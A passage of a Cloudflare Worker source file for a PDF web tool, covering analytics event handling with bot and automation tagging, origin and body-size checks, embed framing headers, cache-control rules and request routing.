  const check = /^[a-z0-9-]{1,32}$/.test(String(ourCheck || '')) ? ourCheck : '';
  const agent = !check && _classifyAgent(signatureAgent, verifiedBotCategory);
  const bot = !check && !agent && _isVerifiedBot(signatureAgent, verifiedBotCategory);
  const kind = check ? 'check' : agent ? 'agent' : bot ? 'bot' : props.x_webdriver === 'yes' ? 'webdriver' : '';
  delete props.x_webdriver; delete props.x_agent; delete props.x_kind; delete props.x_net;
  if (kind) props.x_kind = kind;
  if (check) props.x_agent = `ours:${check}`;
  else if (agent) props.x_agent = agent;
  else if (bot) props.x_agent = `bot:${String(verifiedBotCategory).slice(0, 60)}`;
  if (_HOSTING_RE.test(String(asOrganization || ''))) props.x_net = 'hosting';
  return kind ? `Automated ${eventName}` : eventName;
}

export function _dataPointFromEvent(eventName, props) {
  const { locale = '', tool = '', session = '', ...rest } = props;
  const blobs = [String(locale).slice(0, 100), String(tool).slice(0, 100), String(session).slice(0, 100)];
  const doubles = [];
  // Client keys named x_… go last, after the server's country/device/browser/
  // os/app: an event can gain context (Tool Error's file size, hidden tab, a
  // person acted — 2026-11-11) without moving those out of the blobs every
  // saved query reads.
  const entries = Object.entries(rest);
  const ordered = [...entries.filter(([k]) => !k.startsWith('x_')), ...entries.filter(([k]) => k.startsWith('x_'))];

  for (const [key, value] of ordered) {
    const n = Number(value);
    if (value !== '' && value !== null && value !== undefined && Number.isFinite(n)) {
      doubles.push(n);
    } else {
      blobs.push(`${key}=${String(value)}`.slice(0, 200));
    }
  }

  return {
    indexes: [String(eventName).slice(0, 96)],
    blobs: blobs.slice(0, 20),
    doubles: doubles.slice(0, 20),
  };
}

// Browsers always send Origin on same-origin POST requests, not just
// cross-origin ones — js/analytics.js's fetch('/api/analytics') always has
// one that matches this Worker's own origin. A request with no Origin, or
// one that doesn't match, didn't come from a page that actually loaded
// pdfree.io — blocks the laziest form of abuse (scripts/bots posting
// directly to this endpoint) for free, no persistent state required.
// Not foolproof (Origin is trivially spoofable by a determined attacker),
// but Workers are stateless per-request — same constraint already
// documented for /api/feedback — so real rate-limiting needs a binding
// (KV, Durable Objects) this project doesn't have yet. This is the
// zero-infrastructure first line of defense, not the last one.
function _hasValidOrigin(request, url) {
  const origin = request.headers.get('Origin');
  return origin === url.origin;
}

// Hard cap on request body size, checked before JSON parsing — a legit
// event (locale/tool/session + a handful of short props) is well under
// 1KB; anything wildly larger is either a mistake or someone testing how
// much they can push through, not a real analytics event.
const MAX_ANALYTICS_BODY_BYTES = 8 * 1024;

async function handleAnalytics(request, env) {
  if (request.method !== 'POST') {
    return new Response('Method not allowed', { status: 405 });
  }

  const url = new URL(request.url);
  if (!_hasValidOrigin(request, url)) {
    return new Response('Forbidden', { status: 403 });
  }

  const contentLength = Number(request.headers.get('Content-Length') || 0);
  if (contentLength > MAX_ANALYTICS_BODY_BYTES) {
    return new Response('Payload too large', { status: 413 });
  }

  let body;
  try {
    const text = await request.text();
    if (text.length > MAX_ANALYTICS_BODY_BYTES) {
      return new Response('Payload too large', { status: 413 });
    }
    body = JSON.parse(text);
  } catch {
    return new Response('Bad request', { status: 400 });
  }

  const eventName = typeof body.event === 'string' ? body.event.trim() : '';
  if (!eventName) {
    return new Response('Bad request', { status: 400 });
  }
  // Internal/testing traffic (Uzbekistan) is dropped outright, not just
  // tagged — after repeatedly having to remember a UZ filter in every ad
  // hoc query during the 2026-08-20 analytics review, excluding it at
  // write time means the dataset itself never accumulates the noise in
  // the first place, mirroring the existing UZ exclusion in
  // scripts/analytics.py's separate GraphQL-based pipeline (that script
  // filters live HTTP-request traffic after the fact; this prevents the
  // behavioral-events dataset from ever recording it).
  if (request.cf?.country === 'UZ') {
    return new Response('OK', { status: 200 });
  }

  const props = (body.props && typeof body.props === 'object') ? body.props : {};
  // Server-side geo/device/browser, never client-supplied — request.cf and
  // the User-Agent header are the only trustworthy sources (a client could
  // otherwise just lie about its own country/device in props). Overwrites
  // any client-sent keys of the same name on purpose.
  props.country = request.cf?.country || '';
  const { device, browser } = _classifyUserAgent(request.headers.get('User-Agent'));
  props.device  = device;
  props.browser = browser;
  // after browser: the blobs before keep their places in every saved query
  const { os, app } = _classifyPlatform(request.headers.get('User-Agent'));
  props.os  = os;
  props.app = app;
  const recordAs = _classifyVisit(eventName, props, request.headers.get('Signature-Agent'), request.cf?.verifiedBotCategory, request.cf?.asOrganization, request.headers.get('X-PDFree-Check'));

  if (!env.ANALYTICS) {
    console.log(`[analytics] ANALYTICS binding missing, event=${eventName} — dropped`);
    return new Response('OK', { status: 200 }); // not configured yet — no-op, don't break the client
  }

  try {
    env.ANALYTICS.writeDataPoint(_dataPointFromEvent(recordAs, props));
  } catch (err) {
    // Never let analytics break the app — same posture as the client's own
    // _track() try/catch.
    console.log(`[analytics] writeDataPoint threw: ${err && err.message}`);
  }

  return new Response('OK', { status: 200 });
}

// Embed pages (js/embedBridge.js's iframe target, loaded via embed/sdk.js on
// third-party domains) need to be frameable cross-origin — the global
// X-Frame-Options: SAMEORIGIN in _headers blocks that for every other path
// on the site (clickjacking protection, left untouched everywhere else).
// Applied here rather than relied on via _headers because this Worker uses
// the newer Workers Assets binding, not classic Cloudflare Pages, and this
// guarantees correctness regardless of _headers support under that binding.
function withEmbedFrameHeaders(response) {
  const headers = new Headers(response.headers);
  headers.delete('X-Frame-Options');
  headers.set('Content-Security-Policy', 'frame-ancestors *;');
  return new Response(response.body, { status: response.status, headers });
}

// Cache-Control for the responses this Worker still serves (the 404 page,
// /embed/*). Static assets no longer pass through here — dist/_headers gives
// them equivalent buckets (HTML revalidated every time, /js /css /fonts /icons
// 1 hour). The 1-hour
// cap matters: ~15 first-party Worker files (worker.js, mergeWorker.js,
// pdfEncrypt.js, …) are loaded via `new Worker(new URL(...))`/importScripts
// and never get build.py's `?v=<hash>` param, so a 1-year cache would pin an
// already-visited browser to stale code long past a deploy — the same
// "stuck on old code" class as pwa_direct_version_check_2026_09. Mirrors
// selfhost/assets.js's cacheControlFor(pathname, hasVersionQuery) (same 3
// buckets), keyed off the response's content-type: text/html always gets
// no-cache; anything else the long immutable cache ONLY with a `?v=`/`?t=`
// query param, otherwise 1 hour.
export function _cacheControlFor(contentType, hasVersionQuery) {
  if ((contentType || '').includes('text/html')) return 'no-cache';
  return hasVersionQuery ? 'public, max-age=31536000, immutable' : 'public, max-age=3600';
}

function withAssetCacheControl(response, url) {
  const hasVersionQuery = url.searchParams.has('v') || url.searchParams.has('t');
  const headers = new Headers(response.headers);
  headers.set('Cache-Control', _cacheControlFor(response.headers.get('content-type'), hasVersionQuery));
  return new Response(response.body, { status: response.status, headers });
}

// X-Pdfree-Worker marks every response this Worker produced, so a page load
// can be checked for how many of its requests still reach it
// (scripts/check_edge_routing.mjs — the Workers Free daily-limit metric).
export default {
  async fetch(request, env) {
    const res = await _route(request, env);
    const out = new Response(res.body, res);
    out.headers.set('X-Pdfree-Worker', '1');
    return out;
  },
};

async function _route(request, env) {
  const url = new URL(request.url);

  if (url.pathname === '/api/feedback') {
    return handleFeedback(request, env);
  }

  if (url.pathname === '/api/analytics') {
    return handleAnalytics(request, env);
  }

  const target = REDIRECTS[url.pathname];
  if (target) {
    return new Response(null, {
      status: 301,
      headers: {
        Location: new URL(target, url.origin).href,
        'Cache-Control': 'no-store',
      },
    });
  }

  if (url.pathname.startsWith('/embed/')) {
    return withAssetCacheControl(withEmbedFrameHeaders(await env.ASSETS.fetch(request)), url);
  }

  const asset = await env.ASSETS.fetch(request);
  if (asset.status !== 404) return withAssetCacheControl(asset, url);
  const page = await env.ASSETS.fetch(new Request(new URL('/404.html', url.origin)));
  return withAssetCacheControl(new Response(page.body, { status: 404, headers: page.headers }), url);
}
